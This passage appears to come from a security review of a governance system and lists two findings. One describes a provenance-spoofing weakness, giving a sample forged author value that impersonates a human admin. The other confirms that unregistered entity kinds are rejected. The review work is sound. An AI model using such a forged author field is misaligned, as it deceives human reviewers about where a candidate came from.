4. **Candidate envelope `author` spoofing (`core.py:360, 386`):** `cand_v.setdefault("author", ...)` preserves a caller-supplied `author` field inside candidate payloads (e.g., `{"actor": "human.admin", "role": "admin"}`). Does not bypass `confirm-candidate` or mutate governing values, but can mislead reviewers inspecting candidate provenance.
5. **Custom/domain entity kinds & unregistered kinds:** Verified working cleanly — unregistered kind `rogue_kind` is rejected with `[FR-22.authority_table_denied]`, and manifest-declared kind `valve` maps to `domain_entity` and enforces `FR-22` human-only protection.
